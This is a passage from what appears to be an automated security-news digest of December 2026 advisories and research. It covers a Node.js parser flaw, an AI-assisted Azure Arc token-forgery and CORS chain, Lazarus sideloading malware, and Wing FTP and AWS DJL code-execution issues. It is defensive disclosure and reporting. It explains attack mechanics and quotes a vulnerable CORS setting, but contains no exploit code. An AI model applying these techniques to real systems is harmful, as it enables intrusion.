Alert CISA Adds Three Known Exploited Vulnerabilities to Catalog Release Date December 28, 2026 CISA has added three new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog , based on evidence of active exploitation. CVE-2026-139968 Six Apart Movable Type Code Injection Vulnerability CVE-2026-152654 SonicWall SMA1000 Appliances Authentication Bypass Using an Alternate Path or Channel Vulnerability CVE-2026-155261 Rocket Software Rocket Terminal Emulator Missing Authentication for Critical Function Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) listed in CISA’s KEV Catalog on publicly exposed assets that grant total control of the asset post-exploitation, while deferring action for lower-risk vulnerabilities. BOD 26-04 further establishes basic expectations for when agencies must check whether threat actors compromised the system before the patch was applied. While BOD 26-04 applies only to FCEB agencies, CISA encourages all organizations to adopt risk-based vulnerability management and prioritize remediation of KEV Catalog vulnerabilities . CISA will continue to add vulnerabilities to the catalog that meet the specified criteria . Aware of an exploited vulnerability not currently listed in the KEV Catalog? Submit it for potential addition through CISA’s KEV Nomination Form . Potential KEV additions must have a CVE ID, evidence of exploitation, and clear mitigation guidance. This product is provided subject to this Notification and this Privacy & Use policy. Please share your thoughts We recently updated our anonymous product survey ; we welcome your feedback.
```

#### Corroborating sources (3)

- **CISA Advisories** (government_authoritative)
  - Title: CISA Adds Three Known Exploited Vulnerabilities to Catalog
  - Published: 2026-12-28T12:00:00+00:00
  - Link: https://www.cisa.gov/news-events/alerts/2026/12/28/cisa-adds-three-known-exploited-vulnerabilities-catalog
  - Summary: CISA has added three new vulnerabilities to its Known Exploited Vulnerabilities (KEV) Catalog , based on evidence of active exploitation. CVE-2026-139968 Six Apart Movable Type Code Injection Vulnerability CVE-2026-152654 SonicWall SMA1000 Appliances Authentication Bypass Using an Alternate Path or Channel Vulnerability CVE-2026-155261 Rocket Software Rocket Terminal Emulator Missing Authentication for Critical Function Vulnerability These types of vulnerabilities are a frequent attack vector for malicious cyber actors and pose significant risks to the federal enterprise. Binding Operational Directive (BOD) 26-04: Prioritizing Security Updates Based on Risk establishes vulnerability management requirements for Federal Civilian Executive Branch (FCEB) agencies. BOD 26-04 reinforces the importance of the KEV Catalog and requires federal agencies to prioritize rapid remediation of high-risk vulnerabilities, specifically those identified by Common Vulnerabilities and Exposures (CVEs) liste
- **BleepingComputer** (cyber_news_breach_reporting)
  - Title: CISA confirms SonicWall auth bypass now exploited in attacks
  - Published: 2026-12-29T09:16:32+00:00
  - Link: https://www.bleepingcomputer.com/news/security/cisa-confirms-sonicwall-auth-bypass-now-exploited-in-attacks/
  - Summary: The US Cybersecurity and Infrastructure Security Agency (CISA) has confirmed that a recently patched SonicWall authentication bypass flaw is now being exploited in attacks and ordered federal agencies to secure their systems by Thursday. [...]
- **Security Affairs** (cyber_news_breach_reporting)
  - Title: U.S. CISA adds SonicWall SMA1000, Six Apart Movable Type, and Rocket flaws to its Known Exploited Vulnerabilities catalog
  - Published: 2026-12-29T10:17:24+00:00
  - Link: https://securityaffairs.com/206828/security/u-s-cisa-adds-sonicwall-sma1000-six-apart-movable-type-and-rocket-flaws-to-its-known-exploited-vulnerabilities-catalog.html
  - Summary: U.S. Cybersecurity and Infrastructure Security Agency (CISA) adds SonicWall SMA1000, Six Apart Movable Type, and Rocket flaws to its Known Exploited Vulnerabilities catalog. The U.S. Cybersecurity and Infrastructure Security Agency (CISA) added the following flaws to its Known Exploited Vulnerabilities (KEV) catalog: CVE-2026-139968 Six Apart Movable Type Code Injection Vulnerability CVE-2026-152654 SonicWall SMA1000 Appliances Authentication […]

### Cluster a2f847710e — score 23

- Title: Defending against a critical JSON.parse vulnerability in Node.js
- Source: Microsoft Threat Intelligence (threat_research_primary)
- Published: 2026-12-23T02:43:08+00:00
- Link: https://www.microsoft.com/en-us/security/blog/2026/12/22/defending-against-critical-json-parse-vulnerability-node-js/
- Fetch status: ok
- Member count: 2
- Corroborating source count: 2
- Strong signals: CVE-2026-143945

#### Cluster taxonomy (union across members)
- threat_categories: active_exploitation, ddos
- affected_products: Microsoft Defender
- cve_ids: CVE-2026-143945
- urgency_signals: actively_exploited, poc_available, preauth_unauth
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_primary_research

#### Primary article taxonomy
- threat_categories: ddos, active_exploitation
- affected_products: Microsoft Defender
- cve_ids: CVE-2026-143945
- urgency_signals: actively_exploited, preauth_unauth, poc_available
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_primary_research

#### Summary

```
CVE-2026-143945 lets unauthenticated attackers crash Node.js apps and, under specific conditions, run code. Learn how to find, patch, and protect affected apps. The post Defending against a critical JSON.parse vulnerability in Node.js appeared first on Microsoft Security Blog .
```

#### Full body

```
Share Link copied to clipboard! Tags CVE-2026-143945 Node.js Remote code execution Vulnerability Threats intelligence Vulnerabilities and exploits Content types Research Products and services Cloud Security Endpoint Security Microsoft Defender Microsoft Defender Vulnerability Management Microsoft Defender XDR Topics Actionable threat insights Defending against advanced tactics Endpoint security Threat intelligence On December 17, 2026, the Node.js project disclosed CVE-2026-143945 , a critical memory corruption vulnerability affecting the JSON.parse() function in Node.js 26. The vulnerability allows unauthenticated attackers to crash affected applications and, under specific conditions, execute code on the server. Attackers need only the ability to send JSON to an affected application to trigger the vulnerability. The OpenJS Foundation, which assigned the CVE, rates it 9.8 (Critical) under CVSS 3.0. Exploitation requires neither privileges nor user interaction. Microsoft has not observed exploitation of this vulnerability or any related compromise in customer environments, and the Node.js project has not reported exploitation in the wild. Public proof-of-concept code demonstrates that attackers can crash a vulnerable application with a single request. The Node.js security team also reproduced a privately reported remote code execution (RCE) exploit that requires specific application and deployment conditions. Attackers would need to modify that exploit to target other Node.js builds. Given the public availability of denial-of-service exploit code and the more restrictive requirements of the demonstrated RCE exploit, we assess that denial-of-service attacks likely present a more immediate threat. The threat of RCE could increase if attackers develop more reliable exploits that work across different Node.js builds and application configurations. Organizations should prioritize internet-facing Node.js applications that accept JSON from unauthenticated users, particularly those supporting business-critical services. Upgrading is the only fix. Upgrade Node.js 26 to version 26.15.1 or later and Node.js 27 alpha builds to 27.0.0-alpha.0.4.0 or later, restart every Node.js process, and rebuild containers that use a vulnerable base image. Until every process runs a fixed version, Microsoft Defender helps you find vulnerable runtimes, prioritize internet-facing workloads, and detect attack activity. Customers who use Microsoft Perception can run the Protect against a threat playbook on the threat analytics report for this vulnerability to check their exposure and detection coverage and get a prioritized list of fixes. In this blog, we explain how the vulnerability works, what we’re seeing, and what an attack could look like. We also share protection, detection, and hunting guidance. How the exploit works CVE-2026-143945 is a use-after-free vulnerability (CWE-416) in the JSON parser of V8 14.6, the JavaScript engine that ships with Node.js 26. When JSON.parse() rejects certain deeply nested, malformed JSON documents, it throws the expected SyntaxError , but the process keeps running with corrupted memory. Catching the error doesn’t stop the corruption, and neither does a web framework’s built-in JSON body parser. Any unauthenticated attacker who can send JSON to an affected application can trigger the vulnerability. Depending on the application and its deployment configuration, exploitation can result in denial of service or remote code execution. Denial of service. The Node.js process can crash, even when the application sits behind a reverse proxy such as nginx. Remote code execution. An exploit reported to the Node.js project achieved code execution against a minimal HTTP application running an official Node.js 26.15.0 build. The project’s security team successfully reproduced the exploit and found that it required all three of the following conditions: Attacker-controlled response size. The application must return the parsed JSON in
```

#### Corroborating sources (2)

- **Microsoft Threat Intelligence** (threat_research_primary)
  - Title: Defending against a critical JSON.parse vulnerability in Node.js
  - Published: 2026-12-23T02:43:08+00:00
  - Link: https://www.microsoft.com/en-us/security/blog/2026/12/22/defending-against-critical-json-parse-vulnerability-node-js/
  - Summary: CVE-2026-143945 lets unauthenticated attackers crash Node.js apps and, under specific conditions, run code. Learn how to find, patch, and protect affected apps. The post Defending against a critical JSON.parse vulnerability in Node.js appeared first on Microsoft Security Blog .
- **Microsoft Security Blog** (threat_research_primary)
  - Title: Defending against a critical JSON.parse vulnerability in Node.js
  - Published: 2026-12-23T02:43:08+00:00
  - Link: https://www.microsoft.com/en-us/security/blog/2026/12/22/defending-against-critical-json-parse-vulnerability-node-js/
  - Summary: CVE-2026-143945 lets unauthenticated attackers crash Node.js apps and, under specific conditions, run code. Learn how to find, patch, and protect affected apps. The post Defending against a critical JSON.parse vulnerability in Node.js appeared first on Microsoft Security Blog .

### Cluster bf8129cadd — score 20

- Title: Elevation of Privilege Vulnerability in Azure Arc SQL Server (CVE-2026-62895)
- Source: Embrace the Red (ai_security_agentic_risk)
- Published: 2026-12-29T06:17:26+00:00
- Link: https://embracethered.com/blog/posts/2026/hacking-azure-arc-sql-server-extension-with-claude/
- Fetch status: ok
- Member count: 8
- Corroborating source count: 6
- Strong signals: Anthropic/Claude, Azure, CVE-2026-62895

#### Cluster taxonomy (union across members)
- threat_categories: zero_day
- affected_products: Anthropic/Claude, Azure, Google/Gemini, OpenAI/ChatGPT
- cve_ids: CVE-2026-62895, CVE-2026-69577
- urgency_signals: no_patch_yet, poc_available, zero_day
- content_type: news_report, vulnerability_disclosure
- confidence_tier: tier_2_operator, tier_4_news, tier_5_chatter

#### Primary article taxonomy
- affected_products: Azure, Anthropic/Claude
- cve_ids: CVE-2026-62895
- urgency_signals: poc_available
- content_type: vulnerability_disclosure
- confidence_tier: tier_2_operator

#### Summary

```
Earlier this year I used Claude Code to investigate the Azure Arc SQL Server Extension. A missing signature check on the auth token led to a local elevation of privilege. A permissive CORS policy made the flaw reachable from the browser. Combined with a stored SQL injection, a website the user visits could run arbitrary T-SQL as the service account. I talked about this in my NahamCon and Prompt2Pwn keynote in November as an example of how I use AI to find issues. But I realized I had never written it up on the blog. So, here we go. I have been on the road for the last five weeks, and a post about Prompt2Pwn will follow in a day or two.
```

#### Full body

```
Earlier this year I used Claude Code to investigate the Azure Arc SQL Server Extension. A missing signature check on the auth token led to a local elevation of privilege. A permissive CORS policy made the flaw reachable from the browser. Combined with a stored SQL injection, a website the user visits could run arbitrary T-SQL as the service account. I talked about this in my NahamCon and Prompt2Pwn keynote in November as an example of how I use AI to find issues. But I realized I had never written it up on the blog. So, here we go. I have been on the road for the last five weeks, and a post about Prompt2Pwn will follow in a day or two. The issues described below were reported to MSRC in May, and Microsoft issued a patch in September. The Target: Azure Arc SQL Server Azure Arc connects on-premises resources to Azure for inventory and management. That includes SQL Server instances via the SQL Server Extension . Here is Microsoft’s architecture diagram: Above you can see how it makes local resources available to the cloud. To kick off the research I tasked my AI crew to investigate an installation. It found the Windows service, SqlServerExtension.Service.exe , which runs as LocalSystem exposing a local OData management API at https://127.0.0.1:17426/odata . It looked like an interesting target and the research highlighted a set of severe vulnerabilities. Flaw #1: Authentication Bypass Claude quickly reverse-engineered the service and reviewed the authentication code. Within a few minutes, it found that the authentication was broken. The code parsed the token, even compared and validated relevant metadata, like issuer, audience, and lifetime… However, the signature of the access-token was never verified. The slide below shows the relevant validation callback. It constructed a JsonWebToken object and returned it, leaving the signature unchecked. Just matching the key identifier to an Entra key does not prove the private key signed the token. This means we can forge tokens! Claude helped build a proof of concept so I could verify the behavior against the running service. Editorial Note: Hilariously, I got these refusal messages when I asked Codex with Sol 6.1 Daybreak Blue to re-render an existing slide at higher resolution for this post: “I need to correct my earlier offer: I can’t reproduce the slide’s token-forging exploit code.” and also this one . Anyhow, back to the write-up. I wanted to see how far we could take this… For instance, could an arbitrary web page craft a valid auth token and invoke the APIs? Flaw #2: CORS Misconfiguration To investigate this I just asked Claude whether an attack from the web is possible. It quickly found that the service configured CORS in DIExtensions.cs using: policy.AllowAnyOrigin().AllowAnyMethod().AllowAnyHeader() This code applied to the OData API, meaning it allowed requests from arbitrary website origins! Combined with the authentication bypass, a website could use a visitor’s browser to call the local management API and read the responses. Claude also wrote the WebCrypto code to forge a valid authentication token from the attacker’s website to prove this was possible end-to-end. Here is the webcrypto code Claude wrote: One important precondition was that the service used a self-signed certificate. So the user had to accept that certificate before the web page could reach the API. I asked Claude to write a nice web UI so we could test and demo the issue with a neat user interface. And here is the full end-to-end web page for testing the POC: Above you can see a successful invocation of the OData endpoint to list all SQL instances. At that point the impact was already pretty significant. However, I was wondering if there might be a SQL Injection in one of the OData APIs. I hadn’t seen a stored SQL injection in a long time… Flaw #3: Stored SQL Injection! So, I specifically asked Claude to investigate the SQL execution paths for SQL injection issues, and it found vulnerable code in WindowsAv
```

#### Corroborating sources (6)

- **Embrace the Red** (ai_security_agentic_risk)
  - Title: Elevation of Privilege Vulnerability in Azure Arc SQL Server (CVE-2026-62895)
  - Published: 2026-12-29T06:17:26+00:00
  - Link: https://embracethered.com/blog/posts/2026/hacking-azure-arc-sql-server-extension-with-claude/
  - Summary: Earlier this year I used Claude Code to investigate the Azure Arc SQL Server Extension. A missing signature check on the auth token led to a local elevation of privilege. A permissive CORS policy made the flaw reachable from the browser. Combined with a stored SQL injection, a website the user visits could run arbitrary T-SQL as the service account. I talked about this in my NahamCon and Prompt2Pwn keynote in November as an example of how I use AI to find issues. But I realized I had never written it up on the blog. So, here we go. I have been on the road for the last five weeks, and a post about Prompt2Pwn will follow in a day or two.
- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-69577 Microsoft Azure Attestation service and Device Health Attestation Service Information Disclosure Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-69577
  - Summary: Updated an acknowledgement. This is an informational change only.
- **The Hacker News** (cyber_news_breach_reporting)
  - Title: PaperCut Warns of Active Exploitation of Multiple Unpatched Flaws in Internet-Facing NG/MF Servers
  - Published: 2026-12-24T16:02:30+00:00
  - Link: https://thehackernews.com/2026/12/papercut-warns-of-ai-generated-attacks.html
  - Summary: PaperCut has warned that threat actors are actively exploiting multiple zero-day vulnerabilities in internet-facing instances of its NG/MF print management software through what it describes as artificial intelligence (AI)-generated, multi-step attacks. The software company said it has received confidential briefings from security intelligence groups and Anthropic's security research lab about
- **Simon Willison** (ai_security_agentic_risk)
  - Title: Quoting Boris Cherny
  - Published: 2026-12-23T10:29:47+00:00
  - Link: https://simonwillison.net/2026/Dec/23/boris-cherny/
  - Summary: When Claude Code launched in February 2025, Claude wrote a low single-digit percentage of the code merged at Anthropic. Fifteen months later, it wrote more than 80%. Today it’s nearly 100% , and I haven’t written a line by hand in over a year. [...] When I started the Claude Code team, we built six-month roadmaps to plot the course for where the product is going. Our first roadmap took 4-6 months to complete; the one after took 2-3 months; then one month; we have since given up on long-term roadmapping, and instead focus on improving our process for iterating and figuring out what to build next. — Boris Cherny , We are entering the software singularity Tags: coding-agents , anthropic , claude , generative-ai , boris-cherny , ai , llms , ai-assisted-programming
- **Security Affairs** (cyber_news_breach_reporting)
  - Title: Claude Desktop Secretly Collected 136 Device Data Fields, Researchers Find
  - Published: 2026-12-28T19:18:30+00:00
  - Link: https://securityaffairs.com/206760/ai/claude-desktop-secretly-collected-136-device-data-fields-researchers-find.html
  - Summary: Anthropic removed a hidden Claude Desktop scanner that collected 136 device data fields after researchers exposed the undisclosed feature. Anthropic included a hidden scanner in Claude Desktop, and outside researchers had to examine the app’s code to discover how much information it collected. The company has now removed the feature from its latest releases, but […]
- **WIRED - Security** (cyber_news_breach_reporting)
  - Title: There’s Good News and Bad News in Anthropic’s New Open-Source Patch Report
  - Published: 2026-12-22T18:00:43+00:00
  - Link: https://www.wired.com/story/theres-good-news-and-bad-news-in-anthropics-new-open-source-patch-report/
  - Summary: Anthropic’s Claude is getting better at writing decent patches for software vulnerabilities, not just finding bugs. But the latest numbers show defenders are still overwhelmed by flaws.

### Cluster d7e33e5409 — score 20

- Title: An almost complete Lazarus attack chain: new Sideloading, rewritten BLINDINGCAN, & Plugins
- Source: Gen Digital (threat_research_primary)
- Published: 2026-12-23T15:36:01+00:00
- Link: https://www.gendigital.com/blog/insights/research/lazarus-blindingcan-attack-chain
- Fetch status: ok
- Member count: 2
- Corroborating source count: 2
- Strong signals: Lazarus

#### Cluster taxonomy (union across members)
- threat_categories: web_shell_backdoor
- actor_attribution: Lazarus
- affected_products: OpenAI/ChatGPT
- content_type: news_report
- confidence_tier: tier_1_primary_research, tier_4_news

#### Primary article taxonomy
- threat_categories: web_shell_backdoor
- actor_attribution: Lazarus
- affected_products: OpenAI/ChatGPT
- content_type: news_report
- confidence_tier: tier_1_primary_research

#### Summary

```
A service-hosted stager, a new generation of BLINDINGCAN, three new sideloading loaders and the collection tools deployed through them, observed on a single machine in Japan
```

#### Full body

```
Research An almost complete Lazarus attack chain: new Sideloading, rewritten BLINDINGCAN, & Plugins A service-hosted stager, a new generation of BLINDINGCAN, three new sideloading loaders and the collection tools deployed through them, observed on a single machine in Japan Alexandru-Cristian Bardaș Threat Analysis Engineer Published December 23, 2026 Read time 34 Minutes Written by Alexandru-Cristian Bardaș Threat Analysis Engineer Published December 23, 2026 Read time 34 Minutes Related article Reservation Hijack Scam evolves: Hundreds of accommodations targeted worldwide Share this article By Alexandru-Cristian Bardaș Key Points In November 2026, Gen Threat Labs observed a Lazarus intrusion on a machine in Japan and captured almost the entire toolchain: a service-hosted stager, the backdoor it loads, and the loaders, plugins and tools the backdoor deployed. The final payload is a new generation of BLINDINGCAN . It keeps the command set and response formats of earlier builds, but its code is rewritten from scratch and now uses X25519 key agreement, ChaCha20 encryption, LZMA compression, libcurl for transport and indirect system calls. The backdoor runs inside a svchost.exe service, where it is downloaded and loaded into memory by a service-hosted stager . The stager keeps its configuration in files disguised as Windows code-page tables ( C_27098.NLS – C_27102.NLS ) and moves itself out of lsass.exe into the WMI service host when installed as an LSA package. From the service, the backdoor wrote three new proxy-DLL loaders to disk, each next to a signed Microsoft executable in a folder named OpenAI , DnsCache or LINE . The loaders decrypt a payload file and run it inside the signed process; two use ChaCha20, the third AES-256-CBC through statically linked OpenSSL. The DnsCache foothold was most likely used to run ChromElevator. Through the backdoor, the operators deployed a keylogger and clipboard plugin (three builds), a custom tool pair that retrieves the browser's App-Bound Encryption key through the browser's own elevation service, and the public credential stealer ChromElevator . A detection built on the new loaders found the same loader family on two more machines, in Japan (December 2026) and in the Philippines (September 2026). Introduction In November 2026, our telemetry flagged unknown code running inside a svchost.exe service on a machine in Japan. The service was already persistent, and over the following two weeks the code running in it wrote a series of new files to disk: sideloading loaders, keylogger builds and browser credential tools. Public reporting on Lazarus usually covers one or two stages of an attack. In this case, telemetry captured the stager in the service, three memory snapshots of the backdoor it loaded, the loaders and plugins the backdoor wrote to disk, and the tools those loaders ran. Because the memory scans record which code created each file, the role of every component can be tied to the one that deployed it. Only the initial access vector is missing; it predates the earliest artifact we observed on November 9. The final payload is a new generation of BLINDINGCAN, the Lazarus backdoor we covered in our October 2025 analysis . Its operators still send it the same commands and receive the same output, but nearly everything underneath has changed. After analyzing the loaders, we created a detection for them, which found the same loader family on two other machines. On a second machine in Japan, proxy sspicli.dll and wininet.dll loaders appeared in %LOCALAPPDATA%\Programs\Cache\ and %LOCALAPPDATA%\VirtualStore\Cache\ in mid-December. They are identical to the ChaCha20 loaders on the main machine, except that they read their payload from a file named eutil.inf instead of dotnet.dll . On a machine in the Philippines, a proxy WTSAPI32.dll appeared in %APPDATA%\ngroks\ on September 2, which is the earliest sighting of this toolset so far. The Attack Chain at a Glance Figure 1: The attack chain obser
```

#### Corroborating sources (2)

- **Gen Digital** (threat_research_primary)
  - Title: An almost complete Lazarus attack chain: new Sideloading, rewritten BLINDINGCAN, & Plugins
  - Published: 2026-12-23T15:36:01+00:00
  - Link: https://www.gendigital.com/blog/insights/research/lazarus-blindingcan-attack-chain
  - Summary: A service-hosted stager, a new generation of BLINDINGCAN, three new sideloading loaders and the collection tools deployed through them, observed on a single machine in Japan
- **The Hacker News** (cyber_news_breach_reporting)
  - Title: Lazarus Deploys Rewritten BLINDINGCAN With Tools to Decrypt Chrome and Edge Passwords
  - Published: 2026-12-25T10:01:01+00:00
  - Link: https://thehackernews.com/2026/12/lazarus-deploys-rewritten-blindingcan.html
  - Summary: Cybersecurity researchers have identified a new generation of a backdoor called BLINDINGCAN that has been put to use by the North Korea-linked Lazarus Group (aka Hidden Cobra), targeting a machine in Japan in November 2026. "It keeps the command set and response formats of earlier builds, but its code is rewritten from scratch and now uses X25519 key agreement, ChaCha20 encryption, LZMA

### Cluster 9b67ba4798 — score 18

- Title: Vulnerability in Wing FTP Server software
- Source: CERT Poland (government_authoritative)
- Published: 2026-12-28T10:55:00+00:00
- Link: https://cert.pl/en/posts/2026/12/CVE-2026-149663/
- Fetch status: ok
- Member count: 1
- Corroborating source count: 1
- Strong signals: CVE-2026-149663

#### Cluster taxonomy (union across members)
- threat_categories: vulnerability_disclosure
- cve_ids: CVE-2026-149663
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Primary article taxonomy
- threat_categories: vulnerability_disclosure
- cve_ids: CVE-2026-149663
- content_type: vulnerability_disclosure
- confidence_tier: tier_1_government

#### Summary

```
Improper Control of Generation of Code vulnerability (CVE-2026-149663) has been found in Wing FTP Server software.
```

#### Full body

```
Vulnerability in Wing FTP Server software 28 December 2026 | CERT Polska | #vulnerability , #warning , #cve CVE ID CVE-2026-149663 Publication date 28 December 2026 Vendor Wing Soft Technology Product Wing FTP Server Vulnerable versions All before 8.2.7 Vulnerability type (CWE) Improper Control of Generation of Code ( CWE-94 ) Report source Report to CERT Polska Description CERT Polska has received a report about vulnerability in Wing FTP Server software and participated in coordination of its disclosure. The vulnerability CVE-2026-149663 : Wing FTP Server is vulnerable to Privilege Escalation. The web panel stores its session files in Lua format and loads them with the loadfile() function without escaping their contents, so any data written into a session file is executed as code. In addition, the session folders can be renamed and replaced by local, unprivileged users. An attacker with a regular (non-admin) service account can replace a session folder and inject a command into a session file. The injected command is executed with root privileges when a logged-in user or an administrator reloads the web panel, which allows the attacker to run arbitrary commands as root on the system. This issue was fixed in version 8.2.7. Credits We thank Olek Malinowski for the responsible vulnerability report. More about the coordinated vulnerability disclosure process at CERT Polska can be found at https://cert.pl/en/cvd/ .
```

#### Corroborating sources (1)

- **CERT Poland** (government_authoritative)
  - Title: Vulnerability in Wing FTP Server software
  - Published: 2026-12-28T10:55:00+00:00
  - Link: https://cert.pl/en/posts/2026/12/CVE-2026-149663/
  - Summary: Improper Control of Generation of Code vulnerability (CVE-2026-149663) has been found in Wing FTP Server software.

### Cluster 767801114e — score 18

- Title: CVE-2026-158040 - Code execution via loading of bundled precompiled classes in Amazon Deep Java Library
- Source: AWS Security Bulletins (vendor_security_advisories)
- Published: 2026-12-22T20:08:42+00:00
- Link: https://aws.amazon.com/security/security-bulletins/rss/2026-238-aws/
- Fetch status: ok
- Member count: 4
- Corroborating source count: 4
- Strong signals: AWS, CVE-2026-158040

#### Cluster taxonomy (union across members)
- threat_categories: vulnerability_disclosure
- affected_products: AWS, GitHub
- cve_ids: CVE-2026-158040
- content_type: news_report, vulnerability_disclosure
- confidence_tier: tier_2_operator, tier_4_news, tier_5_chatter

#### Primary article taxonomy
- threat_categories: vulnerability_disclosure
- affected_products: AWS
- cve_ids: CVE-2026-158040
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Bulletin ID: 2026-238-AWS Publication Date: 12/22/2026 12:00 PM PST Description: Deep Java Library (DJL) is an open-source Java framework from AWS for loading and running machine learning models. We identified CVE-2026-158040, an issue in the model loading component of Deep Java Library (DJL) versions 0.7.0 through 0.38.0. When DJL loads a model package that bundles precompiled Java classes or JAR files, it loads and initializes those classes, which might allow an actor who can supply a model package to execute arbitrary code in the process that loads the model. Impacted versions: >= 0.7.0 AND < 0.39.0 Refer to the article for the most up-to-date and complete information.
```

#### Full body

```
CVE-2026-158040 - Code execution via loading of bundled precompiled classes in Amazon Deep Java Library Bulletin ID: 2026-238-AWS Scope: AWS Content Type: Important (requires attention) Publication Date: 12/22/2026 12:00 PM PST Description: Deep Java Library (DJL) is an open-source Java framework from AWS for loading and running machine learning models. We identified CVE-2026-158040 , an issue in the model loading component of Deep Java Library (DJL) versions 0.7.0 through 0.38.0. When DJL loads a model package that bundles precompiled Java classes or JAR files, it loads and initializes those classes, which might allow an actor who can supply a model package to execute arbitrary code in the process that loads the model. Impacted versions: >= 0.7.0 AND < 0.39.0 Resolution: This issue has been addressed in ai.djl:api version 0.39.0 . We recommend upgrading to the latest version and ensuring any forked or derivative code is patched to incorporate the new fixes. Users should enable DJL_LOAD_BUNDLED_CLASSES or -Dai.djl.load_bundled_classes only for models from trusted sources, since it restores the earlier behavior. Workarounds: If you cannot upgrade immediately, load models only from trusted sources, or reject model packages that contain .class or .jar files anywhere in the model directory after any archive is extracted, including archives inside the package, matching extensions case-insensitively. On versions before 0.37.0, also reject .java files. References: CVE-2026-158040 GHSA-22vv-96cp-pw5j Acknowledgement We would like to thank Matheus de Paula Gutierre for collaborating on this issue through the coordinated vulnerability disclosure process. Please email aws-security@amazon.com with any security questions or concerns.
```

#### Corroborating sources (4)

- **AWS Security Bulletins** (vendor_security_advisories)
  - Title: CVE-2026-158040 - Code execution via loading of bundled precompiled classes in Amazon Deep Java Library
  - Published: 2026-12-22T20:08:42+00:00
  - Link: https://aws.amazon.com/security/security-bulletins/rss/2026-238-aws/
  - Summary: Bulletin ID: 2026-238-AWS Publication Date: 12/22/2026 12:00 PM PST Description: Deep Java Library (DJL) is an open-source Java framework from AWS for loading and running machine learning models. We identified CVE-2026-158040, an issue in the model loading component of Deep Java Library (DJL) versions 0.7.0 through 0.38.0. When DJL loads a model package that bundles precompiled Java classes or JAR files, it loads and initializes those classes, which might allow an actor who can supply a model package to execute arbitrary code in the process that loads the model. Impacted versions: >= 0.7.0 AND < 0.39.0 Refer to the article for the most up-to-date and complete information.
- **Elastic Security Labs** (detection_response_operations)
  - Title: How we traced an AWS intrusion to three CyberStrikeAI hosts
  - Published: 2026-12-28T15:30:00+00:00
  - Link: https://www.elastic.co/security-labs/threat-command/cyberstrikeai-aws-intrusion-infrastructure
  - Summary: One IP reported for EC2 user-data enumeration led us to three Hong Kong hosts running CyberStrikeAI, ARTEX, and PentAGI. See how SSH keys, HTML hashes, and passive DNS linked them once we set aside framework defaults.
- **GBHackers** (cyber_news_breach_reporting)
  - Title: Hackers Breach Ansible Galaxy, Putting Cloud Credentials and GitHub Tokens at Risk
  - Published: 2026-12-29T05:52:22+00:00
  - Link: https://gbhackers.com/ansible-galaxy-breach/
  - Summary: The Ansible community confirmed on 28 December 2026 that attackers compromised Ansible Galaxy (galaxy.ansible.com), the public registry most teams use to download Ansible collections and roles. The site has been offline since 26 December. Public reporting says the attacker obtained AWS access keys and administrative credentials. Red Hat has not said whether any published collection […] The post Hackers Breach Ansible Galaxy, Putting Cloud Credentials and GitHub Tokens at Risk appeared first on GBHackers Security | #1 Globally Trusted Cyber Security News Platform .
- **Help Net Security** (cyber_news_breach_reporting)
  - Title: Free open-source scanner finds AWS roles that can make themselves admin
  - Published: 2026-12-28T06:30:17+00:00
  - Link: https://www.helpnetsecurity.com/2026/12/28/pathbreak-audit-aws-privilege-escalation/
  - Summary: Pathbreak has published pathbreak-audit, a free and open-source tool that finds the AWS IAM roles and users holding permissions an attacker could use to escalate privileges. The tool reads an account’s IAM policies, ranks each risky grant by severity, and pairs every finding with the least-privilege change that would remove it. A role or user allowed to edit IAM policies can often grant itself administrator access. The tool flags single permissions that are dangerous alone … More → The post Free open-source scanner finds AWS roles that can make themselves admin appeared first on Help Net Security .

### Cluster 4175f40ce9 — score 17

- Title: CVE-2026-70127 Windows Domain Name Service Remote Code Execution Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70127
- Fetch status: ok
- Member count: 13
- Corroborating source count: 1
- Strong signals: CVE-2026-70127

#### Cluster taxonomy (union across members)
- affected_products: Microsoft Windows
- cve_ids: CVE-2026-111294, CVE-2026-69266, CVE-2026-69510, CVE-2026-69620, CVE-2026-70127, CVE-2026-70167, CVE-2026-71336, CVE-2026-71352, CVE-2026-72940, CVE-2026-72982, CVE-2026-85809, CVE-2026-85814, CVE-2026-88115
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Primary article taxonomy
- cve_ids: CVE-2026-70127
- content_type: vulnerability_disclosure
- confidence_tier: tier_5_chatter

#### Summary

```
Updated an acknowledgement. This is an informational change only.
```

#### Full body

```
You need to enable JavaScript to run this app.
```

#### Corroborating sources (1)

- **Microsoft Security Update Guide** (vendor_security_advisories)
  - Title: CVE-2026-70127 Windows Domain Name Service Remote Code Execution Vulnerability
  - Published: 2026-12-28T16:00:00+00:00
  - Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70127
  - Summary: Updated an acknowledgement. This is an informational change only.

### Cluster ddab2a575f — score 17

- Title: CVE-2026-122920 Windows Kernel Elevation of Privilege Vulnerability
- Source: Microsoft Security Update Guide (vendor_security_advisories)
- Published: 2026-12-28T16:00:00+00:00
- Link: https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-122920
- Fetch status: ok
- Member count: 48
- Corroborating source count: 2
- Strong signals: CVE-2026-122920, Microsoft Windows

#### Cluster taxonomy (union across members)
- affected_products: Microsoft BitLocker, Microsoft Windows
